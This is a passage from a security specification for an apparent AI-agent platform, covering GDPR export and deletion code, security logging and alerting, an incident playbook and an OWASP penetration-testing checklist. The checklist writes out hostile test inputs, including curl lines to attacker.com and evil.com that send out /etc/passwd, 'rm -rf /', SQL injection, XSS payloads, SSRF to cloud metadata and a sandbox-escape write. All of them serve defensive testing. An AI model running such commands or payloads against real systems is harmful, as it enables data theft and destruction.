    """Daily task to apply retention policy."""
    db = SessionLocal()
    try:
        DataRetentionPolicy.apply_retention(db)
    finally:
        db.close()

celery_app.conf.beat_schedule["data-retention"] = {
    "task": "app.workers.cleanup.apply_data_retention",
    "schedule": crontab(hour=3, minute=0)  # Daily at 3 AM
}
```

### 7.3 GDPR Compliance - Data Export & Deletion

```python
# app/api/v1/gdpr.py

@router.post("/users/export-data")
async def export_user_data(
    user: User = Depends(get_current_user),
    db: Session = Depends(get_db),
    background_tasks: BackgroundTasks
):
    """
    Export all user data (GDPR Article 15 - Right to access).
    
    Returns:
        Background task to generate export file
    """
    # Create export request
    export_request = DataExportRequest(
        user_id=user.id,
        status="pending",
        requested_at=datetime.utcnow()
    )
    db.add(export_request)
    db.commit()
    
    # Trigger background export
    background_tasks.add_task(generate_data_export, export_request.id)
    
    return {
        "request_id": export_request.id,
        "status": "pending",
        "message": "Your data export is being prepared. You'll receive an email when ready."
    }

async def generate_data_export(request_id: UUID):
    """Generate complete data export for user."""
    db = SessionLocal()
    try:
        request = db.query(DataExportRequest).filter(DataExportRequest.id == request_id).first()
        user_id = request.user_id
        
        export_data = {
            "user": {},
            "workspaces": [],
            "agents": [],
            "files": [],
            "chat_sessions": [],
            "integrations": [],
            "usage_history": []
        }
        
        # 1. User data
        user = db.query(User).filter(User.id == user_id).first()
        export_data["user"] = {
            "email": user.email,
            "name": user.name,
            "plan": user.plan.value,
            "created_at": user.created_at.isoformat(),
        }
        
        # 2. Workspaces
        workspaces = db.query(Workspace).filter(Workspace.user_id == user_id).all()
        for ws in workspaces:
            export_data["workspaces"].append({
                "name": ws.name,
                "created_at": ws.created_at.isoformat()
            })
        
        # 3. Agents
        agents = db.query(Agent).join(Workspace).filter(Workspace.user_id == user_id).all()
        for agent in agents:
            export_data["agents"].append({
                "name": agent.name,
                "system_prompt": agent.system_prompt,
                "created_at": agent.created_at.isoformat()
            })
        
        # 4. Files (metadata only, not content)
        files = db.query(File).join(Folder).join(Workspace).filter(
            Workspace.user_id == user_id
        ).all()
        for file in files:
            export_data["files"].append({
                "name": file.name,
                "type": file.file_type,
                "size_bytes": file.size_bytes,
                "created_at": file.created_at.isoformat()
            })
        
        # 5. Chat history
        sessions = db.query(ChatSession).filter(ChatSession.user_id == user_id).all()
        for session in sessions:
            messages = [
                {
                    "role": msg.role.value,
                    "content": msg.content,
                    "created_at": msg.created_at.isoformat()
                }
                for msg in session.messages
            ]
            export_data["chat_sessions"].append({
                "title": session.title,
                "created_at": session.created_at.isoformat(),
                "messages": messages
            })
        
        # 6. Integrations (without credentials)
        integrations = db.query(Integration).filter(Integration.user_id == user_id).all()
        for integration in integrations:
            export_data["integrations"].append({
                "name": integration.name,
                "type": integration.type.value,
                "created_at": integration.created_at.isoformat()
            })
        
        # 7. Usage history
        usage = db.query(Usage).filter(Usage.user_id == user_id).all()
        for u in usage:
            export_data["usage_history"].append({
                "date": u.date.isoformat(),
                "messages_sent": u.messages_sent,
                "files_uploaded": u.files_uploaded,
                "input_tokens": u.input_tokens,
                "output_tokens": u.output_tokens
            })
        
        # Save to JSON file
        import json
        export_json = json.dumps(export_data, indent=2)
        
        # Upload to S3 (temporary, expires in 7 days)
        s3_client = S3Client()
        export_key = f"exports/{user_id}/{request_id}.json"
        s3_client.upload(export_key, export_json.encode(), "application/json")
        
        # Generate presigned URL (7 days)
        download_url = s3_client.generate_presigned_url(export_key, expiration=604800)
        
        # Update request
        request.status = "completed"
        request.completed_at = datetime.utcnow()
        request.download_url = download_url
        db.commit()
        
        # Send email with download link
        # ... (email service)
        
    except Exception as e:
        logger.error(f"Data export failed: {e}")
        request.status = "failed"
        request.error = str(e)
        db.commit()
    finally:
        db.close()

@router.delete("/users/delete-account")
async def delete_user_account(
    confirmation: str,
    user: User = Depends(get_current_user),
    db: Session = Depends(get_db)
):
    """
    Permanently delete user account and all data (GDPR Article 17 - Right to erasure).
    
    This is IRREVERSIBLE!
    """
    # Require confirmation
    if confirmation != "DELETE MY ACCOUNT":
        raise HTTPException(
            status_code=400,
            detail="Please confirm deletion by sending: 'DELETE MY ACCOUNT'"
        )
    
    user_id = user.id
    
    # 1. Delete files from S3
    files = db.query(File).join(Folder).join(Workspace).filter(
        Workspace.user_id == user_id
    ).all()
    
    s3_client = S3Client()
    for file in files:
        s3_client.delete(file.s3_key)
    
    logger.info(f"Deleted {len(files)} files from S3 for user {user_id}")
    
    # 2. Delete vectors from Qdrant
    rag_service = RAGService()
    rag_service.delete_user_vectors(user_id)
    
    logger.info(f"Deleted vectors for user {user_id}")
    
    # 3. Delete integration credentials
    integrations = db.query(Integration).filter(Integration.user_id == user_id).all()
    
    if settings.USE_SECRETS_MANAGER:
        secrets_manager = SecretsManager()
        for integration in integrations:
            secret_name = f"agentforge/integration/{integration.id}"
            secrets_manager.delete_secret(secret_name)
    
    # 4. Delete database records (cascade)
    # This will cascade delete:
    # - Workspaces -> Folders -> Files
    # - Agents -> AgentFolders, AgentTools, AgentIntegrations
    # - Integrations
    # - ChatSessions -> ChatMessages
    # - Usage records
    
    db.delete(user)
    db.commit()
    
    logger.info(f"Deleted user account {user_id}")
    
    return {
        "message": "Your account and all associated data have been permanently deleted."
    }
```

### 7.4 Anonymization for Analytics

```python
# app/services/analytics_service.py

import hashlib

class AnalyticsService:
    """
    Anonymize data for analytics while preserving insights.
    """
    
    @staticmethod
    def anonymize_user_id(user_id: UUID) -> str:
        """
        One-way hash of user ID for anonymous analytics.
        
        This allows tracking user behavior without exposing identity.
        """
        # Use HMAC with secret salt
        salt = settings.ANALYTICS_SALT
        return hashlib.sha256(f"{user_id}{salt}".encode()).hexdigest()[:16]
    
    @staticmethod
    def track_event(
        user_id: UUID,
        event_name: str,
        properties: Dict[str, Any] = None
    ):
        """Track analytics event with anonymized user ID."""
        anonymized_id = AnalyticsService.anonymize_user_id(user_id)
        
        # Send to analytics service (e.g., Mixpanel, Amplitude)
        analytics_client.track(
            user_id=anonymized_id,
            event=event_name,
            properties=properties or {}
        )
    
    @staticmethod
    def aggregate_usage_stats():
        """Generate aggregate statistics without PII."""
        db = SessionLocal()
        try:
            # Aggregate by plan type (no user identification)
            stats = db.query(
                User.plan,
                func.count(User.id).label('user_count'),
                func.avg(Usage.messages_sent).label('avg_messages'),
                func.avg(Usage.files_uploaded).label('avg_files')
            ).join(Usage).group_by(User.plan).all()
            
            return [
                {
                    "plan": stat.plan.value,
                    "user_count": stat.user_count,
                    "avg_messages_per_day": round(stat.avg_messages, 2),
                    "avg_files_per_day": round(stat.avg_files, 2)
                }
                for stat in stats
            ]
        finally:
            db.close()
```

---

## 8. Monitoring & Incident Response

### 8.1 Security Event Logging

```python
# app/core/security_logging.py

import logging
from typing import Dict, Any
from datetime import datetime
from enum import Enum

class SecurityEventType(str, Enum):
    AUTH_SUCCESS = "auth_success"
    AUTH_FAILURE = "auth_failure"
    AUTH_TOKEN_EXPIRED = "auth_token_expired"
    PERMISSION_DENIED = "permission_denied"
    RATE_LIMIT_EXCEEDED = "rate_limit_exceeded"
    SUSPICIOUS_ACTIVITY = "suspicious_activity"
    DATA_ACCESS = "data_access"
    DATA_MODIFICATION = "data_modification"
    DATA_DELETION = "data_deletion"
    INTEGRATION_ADDED = "integration_added"
    INTEGRATION_REMOVED = "integration_removed"
    SSH_COMMAND_EXECUTED = "ssh_command_executed"
    SSH_COMMAND_BLOCKED = "ssh_command_blocked"
    FILE_UPLOADED = "file_uploaded"
    FILE_DOWNLOADED = "file_downloaded"
    ACCOUNT_DELETED = "account_deleted"

class SecurityLogger:
    """
    Centralized security event logging.
    """
    
    def __init__(self):
        self.logger = logging.getLogger("security")
        
        # Configure separate security log file
        handler = logging.FileHandler("logs/security.log")
        handler.setFormatter(logging.Formatter(
            '%(asctime)s - %(name)s - [%(levelname)s] - %(message)s'
        ))
        self.logger.addHandler(handler)
        self.logger.setLevel(logging.INFO)
    
    def log_event(
        self,
        event_type: SecurityEventType,
        user_id: Optional[UUID] = None,
        details: Dict[str, Any] = None,
        ip_address: str = None,
        user_agent: str = None,
        severity: str = "info"  # info, warning, critical
    ):
        """
        Log security event.
        
        Events are also stored in database for alerting and analysis.
        """
        event = {
            "timestamp": datetime.utcnow().isoformat(),
            "event_type": event_type.value,
            "user_id": str(user_id) if user_id else None,
            "ip_address": ip_address,
            "user_agent": user_agent,
            "details": details or {},
            "severity": severity
        }
        
        # Log to file
        log_method = getattr(self.logger, severity)
        log_method(f"{event_type.value}: {event}")
        
        # Store in database for analysis
        db = SessionLocal()
        try:
            db_event = SecurityEvent(
                event_type=event_type,
                user_id=user_id,
                details=event['details'],
                ip_address=ip_address,
                severity=severity,
                occurred_at=datetime.utcnow()
            )
            db.add(db_event)
            db.commit()
            
            # Check for alert conditions
            self._check_alert_conditions(event_type, user_id, db)
            
        finally:
            db.close()
    
    def _check_alert_conditions(self, event_type: SecurityEventType, user_id: UUID, db: Session):
        """Check if event triggers alerts."""
        # Example: Multiple failed login attempts
        if event_type == SecurityEventType.AUTH_FAILURE:
            recent_failures = db.query(SecurityEvent).filter(
                SecurityEvent.user_id == user_id,
                SecurityEvent.event_type == SecurityEventType.AUTH_FAILURE,
                SecurityEvent.occurred_at > datetime.utcnow() - timedelta(minutes=15)
            ).count()
            
            if recent_failures >= 5:
                self.trigger_alert(
                    alert_type="multiple_auth_failures",
                    user_id=user_id,
                    count=recent_failures
                )
        
        # Example: Suspicious file access patterns
        if event_type == SecurityEventType.FILE_DOWNLOADED:
            recent_downloads = db.query(SecurityEvent).filter(
                SecurityEvent.user_id == user_id,
                SecurityEvent.event_type == SecurityEventType.FILE_DOWNLOADED,
                SecurityEvent.occurred_at > datetime.utcnow() - timedelta(minutes=5)
            ).count()
            
            if recent_downloads >= 50:
                self.trigger_alert(
                    alert_type="excessive_file_downloads",
                    user_id=user_id,
                    count=recent_downloads
                )
    
    def trigger_alert(self, alert_type: str, **kwargs):
        """Trigger security alert."""
        logger.critical(f"SECURITY ALERT: {alert_type} - {kwargs}")
        
        # Send to alerting system (e.g., PagerDuty, Slack)
        # ... implementation

# Singleton instance
security_logger = SecurityLogger()

# Database model for security events
class SecurityEvent(Base):
    __tablename__ = "security_events"
    
    id = Column(UUID(as_uuid=True), primary_key=True, default=uuid.uuid4)
    event_type = Column(String, nullable=False, index=True)
    user_id = Column(UUID(as_uuid=True), ForeignKey("users.id"), nullable=True, index=True)
    details = Column(JSON)
    ip_address = Column(String)
    severity = Column(String, default="info", index=True)
    occurred_at = Column(DateTime, default=datetime.utcnow, index=True)
    
    user = relationship("User")
```

**Usage in endpoints:**

```python
@router.post("/auth/login")
async def login(credentials: LoginRequest, request: Request):
    try:
        user = authenticate(credentials)
        
        # Log successful auth
        security_logger.log_event(
            event_type=SecurityEventType.AUTH_SUCCESS,
            user_id=user.id,
            ip_address=request.client.host,
            user_agent=request.headers.get("user-agent")
        )
        
        return {"token": generate_token(user)}
        
    except AuthenticationError:
        # Log failed auth
        security_logger.log_event(
            event_type=SecurityEventType.AUTH_FAILURE,
            details={"email": credentials.email},
            ip_address=request.client.host,
            user_agent=request.headers.get("user-agent"),
            severity="warning"
        )
        raise HTTPException(status_code=401, detail="Invalid credentials")

@router.delete("/files/{file_id}")
async def delete_file(file_id: UUID, user: User = Depends(get_current_user), request: Request):
    file = verify_file_access(file_id, user.id, db)
    
    # Log data deletion
    security_logger.log_event(
        event_type=SecurityEventType.DATA_DELETION,
        user_id=user.id,
        details={"file_id": str(file_id), "file_name": file.name},
        ip_address=request.client.host,
        severity="info"
    )
    
    # ... delete file
```

### 8.2 Alerting Rules

```python
# app/services/alerting_service.py

from typing import List
import requests

class AlertingService:
    """
    Send security alerts to operations team.
    """
    
    SLACK_WEBHOOK_URL = settings.SLACK_SECURITY_WEBHOOK
    PAGERDUTY_API_KEY = settings.PAGERDUTY_API_KEY
    
    ALERT_THRESHOLDS = {
        "auth_failures_per_user": 5,      # 5 failures in 15 min
        "file_downloads_per_user": 50,    # 50 downloads in 5 min
        "rate_limit_violations": 10,      # 10 violations in 1 hour
        "database_query_timeouts": 5,     # 5 timeouts in 10 min
        "ssh_blocked_commands": 3,        # 3 blocked in 1 hour
    }
    
    @staticmethod
    def send_slack_alert(message: str, severity: str = "warning"):
        """Send alert to Slack."""
        color = {
            "info": "#36a64f",
            "warning": "#ff9900",
            "critical": "#ff0000"
        }.get(severity, "#808080")
        
        payload = {
            "text": f"🔒 *Security Alert*",
            "attachments": [
                {
                    "color": color,
                    "text": message,
                    "footer": "AgentForge Security",
                    "ts": int(datetime.utcnow().timestamp())
                }
            ]
        }
        
        try:
            requests.post(AlertingService.SLACK_WEBHOOK_URL, json=payload, timeout=5)
        except Exception as e:
            logger.error(f"Failed to send Slack alert: {e}")
    
    @staticmethod
    def trigger_pagerduty_incident(title: str, details: Dict):
        """Trigger PagerDuty incident for critical alerts."""
        payload = {
            "routing_key": AlertingService.PAGERDUTY_API_KEY,
            "event_action": "trigger",
            "payload": {
                "summary": title,
                "severity": "critical",
                "source": "agentforge-backend",
                "custom_details": details
            }
        }
        
        try:
            requests.post(
                "https://events.pagerduty.com/v2/enqueue",
                json=payload,
                timeout=5
            )
        except Exception as e:
            logger.error(f"Failed to trigger PagerDuty: {e}")
    
    @staticmethod
    def check_anomalies():
        """
        Periodic task to check for security anomalies.
        """
        db = SessionLocal()
        try:
            # Check 1: Unusual authentication patterns
            recent_failures = db.query(SecurityEvent).filter(
                SecurityEvent.event_type == SecurityEventType.AUTH_FAILURE,
                SecurityEvent.occurred_at > datetime.utcnow() - timedelta(hours=1)
            ).count()
            
            if recent_failures > 100:
                AlertingService.send_slack_alert(
                    f"⚠️ High number of authentication failures: {recent_failures} in the last hour",
                    severity="warning"
                )
            
            # Check 2: Unusual data access
            bulk_downloads = db.query(
                SecurityEvent.user_id,
                func.count(SecurityEvent.id).label('download_count')
            ).filter(
                SecurityEvent.event_type == SecurityEventType.FILE_DOWNLOADED,
                SecurityEvent.occurred_at > datetime.utcnow() - timedelta(minutes=10)
            ).group_by(SecurityEvent.user_id).having(
                func.count(SecurityEvent.id) > 100
            ).all()
            
            for user_id, count in bulk_downloads:
                AlertingService.send_slack_alert(
                    f"⚠️ User {user_id} downloaded {count} files in 10 minutes",
                    severity="critical"
                )
                AlertingService.trigger_pagerduty_incident(
                    title="Potential data exfiltration",
                    details={"user_id": str(user_id), "download_count": count}
                )
            
            # Check 3: Blocked SSH commands
            blocked_ssh = db.query(SecurityEvent).filter(
                SecurityEvent.event_type == SecurityEventType.SSH_COMMAND_BLOCKED,
                SecurityEvent.occurred_at > datetime.utcnow() - timedelta(hours=1)
            ).count()
            
            if blocked_ssh > 10:
                AlertingService.send_slack_alert(
                    f"⚠️ {blocked_ssh} SSH commands blocked in the last hour",
                    severity="warning"
                )
        
        finally:
            db.close()

# Scheduled task
@celery_app.task
def check_security_anomalies():
    """Periodic anomaly detection."""
    AlertingService.check_anomalies()

celery_app.conf.beat_schedule["security-anomaly-check"] = {
    "task": "app.workers.security.check_security_anomalies",
    "schedule": crontab(minute="*/15")  # Every 15 minutes
}
```

### 8.3 Incident Response Playbook

```markdown
# Security Incident Response Playbook

## 1. Detection & Triage

**Severity Levels:**
- **P0 (Critical)**: Active breach, data leak, service compromise
- **P1 (High)**: Potential breach, security vulnerability exploited
- **P2 (Medium)**: Suspicious activity, policy violation
- **P3 (Low)**: Security concern, needs investigation

**Initial Response (< 15 minutes):**
1. Alert received via PagerDuty/Slack
2. On-call engineer acknowledges alert
3. Initial assessment of severity
4. Escalate to security team if P0/P1

## 2. Containment

**Immediate Actions:**

### Data Breach (P0)
- [ ] Isolate affected systems
- [ ] Disable compromised user accounts
- [ ] Revoke affected API keys/tokens
- [ ] Enable additional logging
- [ ] Snapshot current state (logs, DB, etc.)

### Compromised Credentials (P1)
- [ ] Force password reset for affected users
- [ ] Rotate encryption keys
- [ ] Revoke OAuth tokens
- [ ] Audit recent activity

### DDoS Attack (P1)
- [ ] Enable rate limiting
- [ ] Block attacking IP ranges
- [ ] Scale infrastructure
- [ ] Contact CDN/WAF provider

### SSH Command Abuse (P1)
- [ ] Disable SSH integration for affected user
- [ ] Review and block command patterns
- [ ] Audit all SSH executions

## 3. Investigation

**Collect Evidence:**
- Security event logs (last 7 days)
- Database audit logs
- S3 access logs
- Application logs
- Network logs

**Analysis:**
- Identify attack vector
- Determine scope (affected users, data)
- Timeline of events
- Root cause

## 4. Eradication

**Remove Threat:**
- [ ] Patch vulnerabilities
- [ ] Remove malicious code
- [ ] Close security gaps
- [ ] Update firewall rules

## 5. Recovery

**Restore Services:**
- [ ] Verify systems clean
- [ ] Restore from clean backups if needed
- [ ] Re-enable services gradually
- [ ] Monitor for recurrence

## 6. Post-Incident

**Documentation:**
- Write incident report
- Document timeline
- Record lessons learned
- Update playbook

**Notifications:**
- Inform affected users (if applicable)
- Regulatory notifications (GDPR, etc.)
- Public disclosure (if required)

**Prevention:**
- Implement fixes
- Update security policies
- Conduct training
- Schedule follow-up review

## Contact Information

**Security Team:**
- Email: security@example.com
- Slack: #security-incidents
- PagerDuty: security-oncall

**Escalation:**
- CTO: [contact]
- CEO: [contact]
- Legal: [contact]

## Tools & Resources

- Logs: CloudWatch, Datadog
- SIEM: Splunk / ELK
- Forensics: Wireshark, tcpdump
- Communication: Slack, Zoom
```

---

## 9. Penetration Testing Checklist

### 9.1 OWASP Top 10 Coverage

#### A01:2021 – Broken Access Control

**Test Scenarios:**

```bash
# 1. Horizontal privilege escalation
# Try to access another user's data by changing IDs

# Attempt to view another user's workspace
GET /api/workspaces/OTHER_USER_WORKSPACE_ID
Authorization: Bearer YOUR_TOKEN

# Expected: 404 Not Found or 403 Forbidden

# Attempt to delete another user's file
DELETE /api/files/OTHER_USER_FILE_ID
Authorization: Bearer YOUR_TOKEN

# Expected: 404 Not Found or 403 Forbidden

# 2. Vertical privilege escalation
# Try to perform admin actions with regular user token

# Attempt admin endpoint
GET /api/admin/users
Authorization: Bearer REGULAR_USER_TOKEN

# Expected: 403 Forbidden

# 3. IDOR (Insecure Direct Object Reference)
# Enumerate sequential/predictable IDs

GET /api/files/00000000-0000-0000-0000-000000000001
GET /api/files/00000000-0000-0000-0000-000000000002
# ...

# Expected: Always verify ownership, return 404 for non-owned

# 4. Missing function-level access control
# Access admin/internal endpoints without auth

GET /api/v1/internal/metrics
# Expected: 401 Unauthorized

# 5. Path traversal in file operations
POST /api/folders/{folder_id}/files
Content-Type: multipart/form-data

file: ../../etc/passwd
# Expected: Filename sanitized, blocked
```

#### A02:2021 – Cryptographic Failures

**Test Scenarios:**

```bash
# 1. Test HTTPS enforcement
http://api.agentforge.com/api/workspaces
# Expected: Redirect to HTTPS or reject

# 2. Check for sensitive data in URLs
GET /api/integrations?password=secret123
# Expected: Credentials should never be in URLs

# 3. Test encryption at rest
# Verify database credentials are encrypted
SELECT config FROM integrations WHERE id = '...';
# Expected: Encrypted blob, not plaintext

# 4. Test encryption in transit
# Use tools like mitmproxy to inspect traffic
# Expected: All traffic over TLS 1.2+, no sensitive data in plaintext
```

#### A03:2021 – Injection

**Test Scenarios:**

```bash
# 1. SQL Injection in database query tool
POST /api/integrations/{db_integration_id}/query
Content-Type: application/json

{
  "query": "SELECT * FROM users WHERE id = '1' OR '1'='1'; --"
}
# Expected: Blocked by query validator

# 2. NoSQL injection in MongoDB queries (if used)
{
  "filter": {"$gt": ""}
}
# Expected: Input validation rejects

# 3. Command injection in SSH executor
POST /api/ssh/execute
{
  "command": "ls; curl attacker.com?data=$(cat /etc/passwd)"
}
# Expected: Blocked by command validator

# 4. XSS in user-generated content
POST /api/agents
{
  "name": "<script>alert('XSS')</script>",
  "system_prompt": "<img src=x onerror=alert('XSS')>"
}
# Expected: HTML escaped in responses

# 5. LDAP injection (if LDAP used)
# 6. XML injection (if XML parsing used)
```

#### A04:2021 – Insecure Design

**Review:**

- [ ] Architecture diagram reviewed for security gaps
- [ ] Threat model documented
- [ ] Security requirements in design phase
- [ ] Principle of least privilege applied
- [ ] Defense in depth implemented
- [ ] Secure defaults configured

#### A05:2021 – Security Misconfiguration

**Test Scenarios:**

```bash
# 1. Check for verbose error messages
GET /api/nonexistent
# Expected: Generic error, no stack trace

# 2. Check default credentials
# Test with: admin/admin, user/password, etc.
# Expected: No default credentials

# 3. Check directory listing
GET /api/
# Expected: No directory listing

# 4. Check security headers
curl -I https://api.agentforge.com
# Expected headers:
# - X-Content-Type-Options: nosniff
# - X-Frame-Options: DENY
# - Content-Security-Policy: ...
# - Strict-Transport-Security: ...

# 5. Check for exposed admin panels
GET /admin
GET /phpmyadmin
GET /wp-admin
# Expected: 404 or authentication required

# 6. Check for exposed .env files
GET /.env
GET /.git/config
GET /backup.sql
# Expected: 404
```

#### A06:2021 – Vulnerable and Outdated Components

**Audit:**

```bash
# Python dependencies
pip list --outdated
safety check  # Check for known vulnerabilities

# Node dependencies (frontend)
npm audit
npm outdated

# Docker base images
docker scan image_name

# Expected: Regular updates, no critical vulnerabilities
```

#### A07:2021 – Identification and Authentication Failures

**Test Scenarios:**

```bash
# 1. Brute force protection
# Attempt 100 failed logins rapidly
for i in {1..100}; do
  curl -X POST /api/auth/login \
    -d '{"email":"test@example.com","password":"wrong"}'
done
# Expected: Rate limiting kicks in, account lockout

# 2. Weak password policy
POST /api/auth/register
{
  "email": "test@example.com",
  "password": "123"
}
# Expected: Rejected, password too weak

# 3. Session fixation
# Try to reuse old session token after logout
# Expected: Token invalidated

# 4. JWT vulnerabilities
# - Change algorithm to "none"
# - Modify payload without signature
# - Use expired token
# Expected: All rejected

# 5. Missing MFA
# Check if MFA available for sensitive operations
# Expected: MFA option exists (via Clerk)
```

#### A08:2021 – Software and Data Integrity Failures

**Review:**

- [ ] Code signing for deployments
- [ ] Integrity checks for dependencies (checksums)
- [ ] Secure CI/CD pipeline
- [ ] No code execution from untrusted sources
- [ ] Webhook signature verification (Clerk, Stripe)

#### A09:2021 – Security Logging and Monitoring Failures

**Verify:**

```bash
# 1. Check logging coverage
# Verify these events are logged:
- Authentication attempts (success/failure)
- Authorization failures
- Input validation failures
- Data access/modification/deletion
- Rate limit violations
- Security configuration changes

# 2. Check log security
# Verify logs don't contain:
- Passwords
- API keys
- Tokens
- Credit card numbers

# 3. Check alerting
# Trigger suspicious activity
# Expected: Alert sent to security team

# 4. Check log retention
# Verify logs kept for audit period (90-365 days)
```

#### A10:2021 – Server-Side Request Forgery (SSRF)

**Test Scenarios:**

```bash
# 1. SSRF via custom API integration
POST /api/integrations
{
  "type": "custom_api",
  "config": {
    "base_url": "http://169.254.169.254/latest/meta-data/"  # AWS metadata
  }
}
# Expected: Blocked, validate URL is external only

# 2. SSRF via file upload (image URL)
POST /api/files
{
  "url": "http://localhost:5432/admin"
}
# Expected: Block internal IPs

# 3. URL validation
# Test with:
- http://127.0.0.1
- http://localhost
- http://169.254.169.254 (cloud metadata)
- http://[::1]
- http://0.0.0.0
# Expected: All blocked
```

### 9.2 Additional Security Tests

#### Rate Limiting

```bash
# Test per-minute rate limit
for i in {1..100}; do
  curl -H "Authorization: Bearer $TOKEN" \
    https://api.agentforge.com/api/workspaces &
done
wait

# Expected: 429 Too Many Requests after threshold
```

#### File Upload Security

```bash
# 1. Upload malicious file types
curl -F "file=@malware.exe" \
  https://api.agentforge.com/api/folders/{id}/files
# Expected: Rejected

# 2. Upload file with wrong extension
# Create PHP file, rename to .pdf
curl -F "file=@shell.pdf" \
  https://api.agentforge.com/api/folders/{id}/files
# Expected: MIME type validation rejects

# 3. Upload oversized file
dd if=/dev/zero of=large.pdf bs=1M count=200
curl -F "file=@large.pdf" \
  https://api.agentforge.com/api/folders/{id}/files
# Expected: 413 Request Entity Too Large

# 4. Path traversal in filename
curl -F "file=@../../etc/passwd" \
  https://api.agentforge.com/api/folders/{id}/files
# Expected: Filename sanitized

# 5. Zip bomb / decompression bomb
# Upload malicious archive
# Expected: File size validation prevents
```

#### Database Security

```bash
# 1. Test read-only enforcement
POST /api/integrations/{db_id}/query
{
  "query": "UPDATE users SET plan = 'pro' WHERE id = '...'"
}
# Expected: Blocked, only SELECT allowed

# 2. Test query timeout
{
  "query": "SELECT pg_sleep(120)"
}
# Expected: Query cancelled after 30 seconds

# 3. Test result size limit
{
  "query": "SELECT * FROM large_table"
}
# Expected: Results limited to 10000 rows, truncated flag set
```

#### SSH Security

```bash
# 1. Test command blocklist
POST /api/ssh/execute
{
  "command": "rm -rf /"
}
# Expected: Blocked as dangerous

# 2. Test command injection
{
  "command": "ls; curl evil.com/steal?data=$(cat /etc/passwd)"
}
# Expected: Blocked by validator

# 3. Test approval workflow
{
  "command": "npm install"  # Moderate risk
}
# Expected: Requires approval

# 4. Test sandbox escape
{
  "command": "echo breakout > /proc/1/mountinfo"
}
# Expected: Blocked by sandbox
```

### 9.3 Automated Security Scanning

```bash
# SAST (Static Application Security Testing)
bandit -r app/  # Python security linter
semgrep --config=auto app/

# DAST (Dynamic Application Security Testing)
zap-cli quick-scan https://api.agentforge.com
burp-suite-scan --url https://api.agentforge.com

# Dependency scanning
safety check  # Python
npm audit  # Node.js
snyk test  # Multi-language

# Container scanning
trivy image agentforge-backend:latest
docker scan agentforge-backend:latest

# Infrastructure scanning
terraform plan  # Review IaC
checkov -d infrastructure/  # IaC security scanner
```

---

## 10. Security Checklist Summary

### Pre-Launch Security Audit

**Authentication & Authorization:**
- [ ] JWT validation implemented correctly
- [ ] All endpoints require authentication (except public)
- [ ] RBAC enforced based on user plan
- [ ] Resource ownership verified on every request
- [ ] Session timeout configured (24 hours)

**Input Validation:**
- [ ] All API inputs validated with Pydantic schemas
- [ ] XSS prevention (output encoding)
- [ ] SQL injection prevention (parameterized queries)
- [ ] File upload validation (type, size, content)
- [ ] No path traversal vulnerabilities

**Database Security:**
- [ ] User database queries validated (SELECT only)
- [ ] Query timeouts enforced (30 seconds)
- [ ] Result size limits enforced (10000 rows)
- [ ] Read-only connections for user queries
- [ ] Row-level security enabled (RLS)

**SSH Security (Phase 3):**
- [ ] Command allowlist implemented
- [ ] Dangerous commands blocked
- [ ] Approval workflow for moderate-risk commands
- [ ] Sandbox environment configured
- [ ] Comprehensive audit logging

**Credential Storage:**
- [ ] All credentials encrypted at rest (Fernet)
- [ ] Encryption key stored securely (env/Secrets Manager)
- [ ] Key rotation policy documented
- [ ] Credentials never logged

**API Security:**
- [ ] Rate limiting enabled (per-user, per-endpoint)
- [ ] CORS properly configured
- [ ] HTTPS enforced (redirect HTTP)
- [ ] Request size limits enforced
- [ ] Security headers configured (CSP, HSTS, etc.)

**Data Privacy:**
- [ ] Per-user data isolation in DB
- [ ] Per-user vector namespaces in Qdrant
- [ ] S3 bucket policies enforce user separation
- [ ] Data retention policy implemented
- [ ] GDPR data export/deletion endpoints

**Monitoring:**
- [ ] Security event logging enabled
- [ ] Anomaly detection configured
- [ ] Alerting rules configured (Slack/PagerDuty)
- [ ] Incident response playbook documented
- [ ] Regular security log reviews scheduled

**Testing:**
- [ ] Penetration testing completed
- [ ] OWASP Top 10 vulnerabilities tested
- [ ] Automated security scanning in CI/CD
- [ ] Dependency vulnerability scanning enabled
- [ ] Security regression tests added

---

## 11. Emergency Contacts

**Security Team:**
- Email: security@example.com
- Slack: #security-incidents
- Phone: [REDACTED]

**On-Call Engineer:**
- PagerDuty: security-oncall
- Rotation: Weekly

**Escalation:**
- CTO: [contact]
- CEO: [contact]
- Legal: [contact]

**External Resources:**
- AWS Support: Premium
- Security Consultant: [contact]
- Law Enforcement: [local cybercrime unit]

---

## Document Control

**Review Schedule:** Quarterly  
**Next Review:** May 12, 2026  
**Approved By:** CTO, Head of Security  
**Classification:** Internal - Security Critical

**Changelog:**
- 2026-02-12 v1.0: Initial specification

---

**END OF SECURITY SPECIFICATION**
